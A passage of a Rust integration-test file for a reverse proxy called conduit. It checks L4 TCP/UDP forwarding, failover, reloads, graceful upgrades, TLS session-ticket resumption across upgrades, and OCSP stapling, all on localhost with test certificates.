    let c2 = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    for c in [&c1, &c2] {
        c.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
    }
    let ask = |c: &std::net::UdpSocket, msg: &[u8]| {
        let mut buf = [0u8; 2048];
        // The listener may not be bound yet right after start.
        for _ in 0..20 {
            c.send_to(msg, ("127.0.0.1", both_port)).unwrap();
            c.set_read_timeout(Some(Duration::from_millis(250)))
                .unwrap();
            if let Ok(n) = c.recv(&mut buf) {
                return buf[..n].to_vec();
            }
        }
        panic!("no UDP reply");
    };
    assert_eq!(ask(&c1, b"one"), b"UA:one");
    assert_eq!(ask(&c2, b"two"), b"UA:two");
    assert_eq!(ask(&c1, b"three"), b"UA:three");

    // A dead first upstream: the next one answers.
    let mut s = open(failover_port);
    assert_eq!(read_n(&mut s, 2), b"B:");
    s.write_all(b"ping").unwrap();
    assert_eq!(read_n(&mut s, 4), b"ping");

    // Outside allow: closed at once, the backend never connected to.
    let mut s = open(denied_port);
    let mut buf = [0u8; 8];
    assert_eq!(s.read(&mut buf).unwrap_or(0), 0);

    // PROXY protocol v1 to the backend, then the client's bytes.
    let mut s = open(pp_port);
    assert_eq!(read_n(&mut s, 2), b"A:");
    s.write_all(b"after the header").unwrap();
    assert_eq!(read_n(&mut s, 16), b"after the header");
    let local = s.local_addr().unwrap();
    assert_eq!(
        firsts.lock().unwrap().last().unwrap(),
        &format!(
            "PROXY TCP4 127.0.0.1 127.0.0.1 {} {pp_port}\r\n",
            local.port()
        )
    );

    // Idle for longer than idle_timeout: closed.
    let mut s = open(idle_port);
    assert_eq!(read_n(&mut s, 2), b"A:");
    let t = Instant::now();
    assert_eq!(s.read(&mut buf).unwrap_or(0), 0);
    let waited = t.elapsed();
    assert!(
        waited >= Duration::from_millis(900) && waited < Duration::from_secs(4),
        "{waited:?}"
    );

    // A reload moves new connections to another upstream; the listeners stay.
    std::fs::write(&cfg_path, config(echo_b)).unwrap();
    signal(proxy.child.id(), "-HUP");
    wait_until("the new upstream", Duration::from_secs(10), || {
        let mut s = open(tcp_port);
        read_n(&mut s, 2) == b"B:"
    });

    let m = http(admin, "localhost", "/metrics", &[]).body;
    let l4 = |labels: &[&str]| metric(&m, "conduit_l4_connections_total", labels).unwrap_or(0.0);
    assert!(l4(&["stream=\"plain\"", "result=\"ok\""]) >= 2.0);
    assert_eq!(
        l4(&["stream=\"both\"", "protocol=\"udp\"", "result=\"ok\""]),
        2.0
    );
    assert_eq!(l4(&["stream=\"denied\"", "result=\"refused\""]), 1.0);
    assert!(
        metric(
            &m,
            "conduit_l4_bytes_total",
            &["stream=\"plain\"", "direction=\"in\""]
        )
        .unwrap()
            >= 1_000_000.0
    );
    let journal = std::fs::read_to_string(dir.join("conduit.log")).unwrap();
    assert!(!journal.contains("ERROR"), "{journal}");

    // A graceful upgrade hands the TCP listeners over; the UDP ones are bound again
    // (SO_REUSEPORT) by the new process. Both keep answering once the old one is gone.
    let mut old = proxy;
    let new = Proxy {
        child: spawn(&cfg_path, &["--upgrade"], "new.log"),
        dir: dir.clone(),
    };
    let sock = dir.join("upgrade.sock");
    wait_until("the upgrade socket", Duration::from_secs(5), || {
        sock.exists()
    });
    signal(old.child.id(), "-QUIT");
    let status = wait_exit(&mut old.child, Duration::from_secs(20));
    assert!(status.success(), "old process exited with {status}");
    let mut s = open(tcp_port);
    assert_eq!(read_n(&mut s, 2), b"B:");
    s.write_all(b"new process").unwrap();
    assert_eq!(read_n(&mut s, 11), b"new process");
    let c3 = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    assert_eq!(ask(&c3, b"after"), b"UA:after");
    drop(new);
}

/// Sessions resumed across a graceful upgrade, as `tls.session_tickets` promises; with
/// `dir` unset (and no STATE_DIRECTORY) each process has its own keys and they are not.
#[test]
fn session_tickets_survive_upgrades() {
    for shared in [true, false] {
        let dir = test_dir(if shared {
            "tickets-shared"
        } else {
            "tickets-own"
        });
        let (upstream, _) = echo_upstream();
        let (https_port, http_port) = (free_port(), free_port());
        let (cert, key) = self_signed(&dir, "app", &["app.tickets.test"]);
        let tickets = if shared {
            format!("  session_tickets: {{ dir: {}/tickets }}\n", dir.display())
        } else {
            String::new()
        };
        let cfg_path = dir.join("conduit.yaml");
        std::fs::write(
            &cfg_path,
            format!(
                r#"
server:
  threads: 2
  shutdown_grace: 1s
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
  https: ["127.0.0.1:{https_port}"]
tls:
  certs:
    - {{ name: app, cert: {cert}, key: {key} }}
{tickets}sites:
  - id: app
    hosts: [app.tickets.test]
    upstream: http://127.0.0.1:{upstream}
"#,
                d = dir.display(),
                cert = cert.display(),
                key = key.display(),
            ),
        )
        .unwrap();
        let mut old = Proxy {
            child: Command::new(env!("CARGO_BIN_EXE_conduit"))
                .die_with_tests()
                .args(["run", "-c"])
                .arg(&cfg_path)
                .env_remove("STATE_DIRECTORY")
                .stdout(Stdio::null())
                .stderr(std::fs::File::create(dir.join("old.log")).unwrap())
                .spawn()
                .unwrap(),
            dir: dir.clone(),
        };
        wait_for_port(https_port);
        let get = |v: SslVersion, s: Option<&SslSession>| {
            mtls_get(
                https_port,
                "app.tickets.test",
                "app.tickets.test",
                v,
                None,
                s,
                &[],
            )
        };
        let versions = [SslVersion::TLS1_2, SslVersion::TLS1_3];
        let sessions: Vec<SslSession> = versions
            .iter()
            .map(|v| {
                let first = get(*v, None);
                assert_eq!(first.resp.status, 200);
                // Resumes on the same process either way.
                let again = get(*v, Some(&first.session));
                assert!(again.reused, "{v:?} on the same process");
                again.session
            })
            .collect();
        if shared {
            let mode = std::fs::metadata(dir.join("tickets/keys")).unwrap();
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(mode.permissions().mode() & 0o777, 0o600);
        }

        let new = Proxy {
            child: Command::new(env!("CARGO_BIN_EXE_conduit"))
                .die_with_tests()
                .args(["run", "-c"])
                .arg(&cfg_path)
                .arg("--upgrade")
                .env_remove("STATE_DIRECTORY")
                .stdout(Stdio::null())
                .stderr(std::fs::File::create(dir.join("new.log")).unwrap())
                .spawn()
                .unwrap(),
            dir: dir.clone(),
        };
        let sock = dir.join("upgrade.sock");
        wait_until("the upgrade socket", Duration::from_secs(5), || {
            sock.exists()
        });
        signal(old.child.id(), "-QUIT");
        let status = wait_exit(&mut old.child, Duration::from_secs(20));
        assert!(status.success(), "old process exited with {status}");
        for (v, s) in versions.iter().zip(&sessions) {
            let after = get(*v, Some(s));
            assert_eq!(after.resp.status, 200);
            assert_eq!(
                after.reused, shared,
                "{v:?} after the upgrade, shared keys {shared}"
            );
        }
        drop(new);
    }
}

fn run_openssl(dir: &Path, args: &[&str]) {
    let out = Command::new("openssl")
        .current_dir(dir)
        .args(args)
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "openssl {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
}

/// OCSP stapling against `openssl ocsp` as the CA's responder: a certificate naming the
/// responder gets its answer stapled, one without a responder gets none.
#[test]
fn ocsp_stapling() {
    use openssl::ocsp::{OcspCertId, OcspCertStatus, OcspResponse};
    use openssl::ssl::StatusType;
    let dir = test_dir("ocsp");
    let (ocsp_port, https_port, http_port, admin) =
        (free_port(), free_port(), free_port(), free_port());
    let (upstream, _) = echo_upstream();
    // A CA, and a leaf that names the CA's OCSP responder.
    run_openssl(
        &dir,
        &[
            "req",
            "-x509",
            "-newkey",
            "ec",
            "-pkeyopt",
            "ec_paramgen_curve:P-256",
            "-nodes",
            "-keyout",
            "ca.key",
            "-out",
            "ca.crt",
            "-days",
            "2",
            "-subj",
            "/CN=Test OCSP CA",
            "-addext",
            "basicConstraints=critical,CA:TRUE",
            "-addext",
            "keyUsage=critical,keyCertSign,cRLSign,digitalSignature",
        ],
    );
    run_openssl(
        &dir,
        &[
            "req",
            "-newkey",
            "ec",
            "-pkeyopt",
            "ec_paramgen_curve:P-256",
            "-nodes",
            "-keyout",
            "leaf.key",
            "-out",
            "leaf.csr",
            "-subj",
            "/CN=ocsp.test",
        ],
    );
    std::fs::write(
        dir.join("leaf.ext"),
        format!("subjectAltName=DNS:ocsp.test\nauthorityInfoAccess=OCSP;URI:http://127.0.0.1:{ocsp_port}\n"),
    )
    .unwrap();
    run_openssl(
        &dir,
        &[
            "x509",
            "-req",
            "-in",
            "leaf.csr",
            "-CA",
            "ca.crt",
            "-CAkey",
            "ca.key",
            "-set_serial",
            "0x1234",
            "-days",
            "2",
            "-extfile",
            "leaf.ext",
            "-out",
            "leaf.crt",
        ],
    );
    let chain = std::fs::read_to_string(dir.join("leaf.crt")).unwrap()
        + &std::fs::read_to_string(dir.join("ca.crt")).unwrap();
    std::fs::write(dir.join("chain.pem"), chain).unwrap();
    let (plain_cert, plain_key) = self_signed(&dir, "plain", &["plain.test"]);
    let leaf = X509::from_pem(&std::fs::read(dir.join("leaf.crt")).unwrap()).unwrap();
    let ca = X509::from_pem(&std::fs::read(dir.join("ca.crt")).unwrap()).unwrap();
    std::fs::write(
        dir.join("index.txt"),
        "V\t301231235959Z\t\t1234\tunknown\t/CN=ocsp.test\n",
    )
    .unwrap();
    struct Kill(Child);
    impl Drop for Kill {
        fn drop(&mut self) {
            let _ = self.0.kill();
        }
    }
    let _responder = Kill(
        Command::new("openssl")
            .current_dir(&dir)
            .args([
                "ocsp",
                "-index",
                "index.txt",
                "-port",
                &ocsp_port.to_string(),
                "-rsigner",
                "ca.crt",
                "-rkey",
                "ca.key",
                "-CA",
                "ca.crt",
                "-nmin",
                "60",
            ])
            .stdout(Stdio::null())
            .stderr(std::fs::File::create(dir.join("responder.log")).unwrap())
            .spawn()
            .unwrap(),
    );
    // Not wait_for_port: `openssl ocsp` serves one connection at a time and an empty one
    // stalls it.
    let rlog = dir.join("responder.log");
    wait_until("the OCSP responder", Duration::from_secs(10), || {
        std::fs::read_to_string(&rlog).is_ok_and(|l| l.contains("waiting for OCSP client"))
    });

    let cfg_path = dir.join("conduit.yaml");
    std::fs::write(
        &cfg_path,
        format!(
            r#"
server:
  threads: 2
  pid_file: {d}/conduit.pid
  upgrade_sock: {d}/upgrade.sock
listen:
  http: ["127.0.0.1:{http_port}"]
  https: ["127.0.0.1:{https_port}"]
admin:
  listen: "127.0.0.1:{admin}"
tls:
  certs:
    - {{ name: ocsp, cert: {d}/chain.pem, key: {d}/leaf.key }}
    - {{ name: plain, cert: {pc}, key: {pk} }}
sites:
  - id: app
    hosts: [ocsp.test, plain.test]
    upstream: http://127.0.0.1:{upstream}
"#,
            d = dir.display(),
            pc = plain_cert.display(),
            pk = plain_key.display(),
        ),
    )
    .unwrap();
    let _proxy = Proxy {
        child: spawn(&cfg_path, &[], "conduit.log"),
        dir: dir.clone(),
    };
    wait_for_port(https_port);
    // The stapled answer a client asking for one gets, if any.
    let staple = |sni: &str| -> Option<Vec<u8>> {
        let mut b = SslConnector::builder(SslMethod::tls()).unwrap();
        b.set_verify(SslVerifyMode::NONE);
        let connector = b.build();
        let mut ssl = connector
            .configure()
            .unwrap()
            .verify_hostname(false)
            .into_ssl(sni)
            .unwrap();
        ssl.set_status_type(StatusType::OCSP).unwrap();
        let tcp = TcpStream::connect(("127.0.0.1", https_port)).unwrap();
        tcp.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
        let mut s = SslStream::new(ssl, tcp).unwrap();
        s.connect().unwrap();
        let got = s.ssl().ocsp_status().map(<[u8]>::to_vec);
        let _ = s.shutdown();
        got
    };
    wait_until("a stapled answer", Duration::from_secs(20), || {
        staple("ocsp.test").is_some()
    });
    let der = staple("ocsp.test").unwrap();
    let resp = OcspResponse::from_der(&der).unwrap();
    let basic = resp.basic().unwrap();
    let id = OcspCertId::from_cert(MessageDigest::sha1(), &leaf, &ca).unwrap();
    let status = basic
        .find_status(&id)
        .expect("an answer about this certificate");
    assert_eq!(status.status, OcspCertStatus::GOOD);
    assert!(status.next_update().is_some());
    // No responder named: nothing stapled.
    assert!(staple("plain.test").is_none());
    let m = http(admin, "localhost", "/metrics", &[]).body;
    assert_eq!(metric(&m, "conduit_tls_ocsp_staples", &[]), Some(1.0));
    assert!(metric(&m, "conduit_tls_ocsp_stapled_total", &[]).unwrap() >= 2.0);
    let journal = std::fs::read_to_string(dir.join("conduit.log")).unwrap();
    assert!(
        journal.contains("OCSP: stapling an answer for certificate \"ocsp\""),
        "{journal}"
    );
}
